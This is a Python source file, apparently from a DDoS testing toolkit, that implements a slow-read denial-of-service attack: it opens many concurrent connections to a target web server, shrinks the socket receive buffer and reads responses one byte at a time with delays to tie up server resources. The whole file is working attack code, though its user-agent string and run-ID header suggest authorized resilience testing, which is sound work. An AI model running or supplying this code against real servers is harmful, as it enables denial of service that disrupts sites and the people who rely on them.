from __future__ import annotations

import asyncio
import socket
import ssl
import time
from typing import Any, Optional
from urllib.parse import urlsplit

from attack.base import BaseAttacker


class SlowReadAttack(BaseAttacker):
    name = "slow_read"
    description = "Controlled response backpressure with small, delayed socket reads"

    async def run(
        self,
        target: str,
        port: Optional[int] = None,
        path: Optional[str] = None,
        connections: int = 20,
        read_delay: float = 1.0,
        chunk_size: int = 1,
        receive_buffer: int = 1024,
        verify_tls: bool = True,
        run_id: str = "",
        **kwargs: Any,
    ) -> None:
        parsed = urlsplit(target if "://" in target else f"//{target}")
        scheme = parsed.scheme or ("https" if port == 443 else "http")
        host = parsed.hostname or target
        destination_port = parsed.port or port or (443 if scheme == "https" else 80)
        request_path = path or parsed.path or "/"
        if not request_path.startswith("/"):
            request_path = f"/{request_path}"
        context = None
        if scheme == "https":
            context = ssl.create_default_context() if verify_tls else ssl._create_unverified_context()
        durations: list[float] = []
        error_types: dict[str, int] = {}

        async def read_slowly() -> None:
            started = time.monotonic()
            writer: Optional[asyncio.StreamWriter] = None
            try:
                reader, writer = await asyncio.open_connection(
                    host,
                    destination_port,
                    ssl=context,
                    server_hostname=host if context else None,
                )
                raw_socket = writer.get_extra_info("socket")
                if raw_socket:
                    raw_socket.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, receive_buffer)
                request = (
                    f"GET {request_path} HTTP/1.1\r\nHost: {host}\r\n"
                    "User-Agent: ddos-toolkit-authorized-slow-read/2\r\n"
                    "Accept: */*\r\n"
                    + (f"X-DDoS-Run-ID: {run_id}\r\n" if run_id else "")
                    + "Connection: close\r\n\r\n"
                ).encode()
                writer.write(request)
                await writer.drain()
                self.session.stats.requests_attempted += 1
                self.session.stats.packets_sent += 1
                self.session.stats.packets_local_sent += 1
                self.session.stats.bytes_sent += len(request)
                while not self.session.is_stopped:
                    chunk = await reader.read(max(1, chunk_size))
                    if not chunk:
                        break
                    self.session.stats.bytes_received += len(chunk)
                    await asyncio.sleep(max(0.001, read_delay))
                self.session.stats.passed_count += 1
            except asyncio.TimeoutError:
                self.session.stats.errors += 1
                error_types["timeout"] = error_types.get("timeout", 0) + 1
            except (ConnectionError, OSError, ssl.SSLError) as exc:
                self.session.stats.errors += 1
                key = type(exc).__name__
                error_types[key] = error_types.get(key, 0) + 1
            finally:
                durations.append(time.monotonic() - started)
                if writer:
                    writer.close()
                    try:
                        await writer.wait_closed()
                    except (ConnectionError, ssl.SSLError):
                        pass

        tasks = [asyncio.create_task(read_slowly()) for _ in range(connections)]
        self.session._connection_durations = durations
        self.session._error_types = error_types
        try:
            await self.session.wait_for_stop()
        finally:
            for task in tasks:
                task.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
            self.session.stats.error_types = dict(error_types)
